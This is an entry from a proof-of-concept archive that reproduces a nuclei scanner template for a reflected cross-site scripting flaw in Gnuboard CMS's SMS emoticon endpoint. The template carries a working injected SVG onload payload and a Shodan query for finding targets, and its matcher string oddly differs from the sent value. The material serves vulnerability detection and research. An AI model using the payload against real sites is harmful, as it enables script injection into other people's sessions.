---
title: 'gnuboard-sms-xss: Gnuboard CMS - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: gnuboard
product: Gnuboard CMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/gnuboard/gnuboard-sms-xss.yaml
biupoc_url: https://poc.biu.life/ti/NTsaSiGxrbgdBncXo-m9ZMluEHhuehB6AriJ1tjINRN5XmonZbu4CNMLxpq1lC8SfN8kh_oPT2pWRq6M3HPxKj72joJLg6Os
references:
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.0.1
- https://github.com/projectdiscovery/nuclei-templates/blob/main/vulnerabilities/other/gnuboard-sms-xss.yaml
- https://security.snyk.io/vuln/SNYK-PYTHON-GNUBOARD-6828785
- https://github.com/advisories/GHSA-q4rc-8r6m-mw3q
- https://scanrepeat.com/vulnerability-database/gnuboard-cross-site-scripting
- https://huntr.com/bounties/25775287-88cd-4f00-b978-692d627dff04
- https://github.com/gnuboard/g6/issues/314
- https://github.com/gnuboard/gnuboard5/issues/131
- https://blog.csdn.net/qq_59327632/article/details/130889240
- https://gist.github.com/c8c51f0653701a20bcaa17da5f86c932
---

# gnuboard-sms-xss: Gnuboard CMS - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NTsaSiGxrbgdBncXo-m9ZMluEHhuehB6AriJ1tjINRN5XmonZbu4CNMLxpq1lC8SfN8kh_oPT2pWRq6M3HPxKj72joJLg6Os) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Gnuboard CMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Gnuboard CMS contains a cross-site scripting vulnerability which allows remote attackers to inject arbitrary JavaScript into the responses returned by the server.

## PoC

```yaml
id: gnuboard-sms-xss

info:
  name: Gnuboard CMS - Cross-Site Scripting
  author: gy741
  severity: medium
  description: Gnuboard CMS contains a cross-site scripting vulnerability which allows remote attackers to inject arbitrary JavaScript into the responses returned by the server.
  reference:
    - https://sir.kr/g5_pds/4788?page=5
    - https://github.com/gnuboard/gnuboard5/commit/8182cac90d2ee2f9da06469ecba759170e782ee3
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 5.4
    cwe-id: CWE-79,CWE-83
    cpe: cpe:2.3:a:gnuboard:gnuboard5:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.html:"Gnuboard"
    product: gnuboard5
    vendor: gnuboard
  tags: xss,gnuboard,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/plugin/sms5/ajax.sms_emoticon.php?arr_ajax_msg=gnuboard<svg+onload=alert(document.domain)>"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"0nuboard<svg onload=alert(document.domain)>"'

      - type: word
        part: header
        words:
          - "text/html"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100bd258a0c4df21a9f950f2b5fd8b57e34fe6ebb11c6a227b26b7bf47c9bd81612022100b38fbab3265c35ff47fc17da0acd51b596b51b21a76b7332011a65134f5b04c8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_gnuboard-sms-xss-gnuboard-cms-cross-site-scripting.yaml`](../../pocs/2025/2025_gnuboard-sms-xss-gnuboard-cms-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/gnuboard/gnuboard-sms-xss.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.0.1
- https://github.com/projectdiscovery/nuclei-templates/blob/main/vulnerabilities/other/gnuboard-sms-xss.yaml
- https://security.snyk.io/vuln/SNYK-PYTHON-GNUBOARD-6828785
- https://github.com/advisories/GHSA-q4rc-8r6m-mw3q
- https://scanrepeat.com/vulnerability-database/gnuboard-cross-site-scripting
- https://huntr.com/bounties/25775287-88cd-4f00-b978-692d627dff04
- https://github.com/gnuboard/g6/issues/314
- https://github.com/gnuboard/gnuboard5/issues/131
- https://blog.csdn.net/qq_59327632/article/details/130889240
- https://gist.github.com/c8c51f0653701a20bcaa17da5f86c932
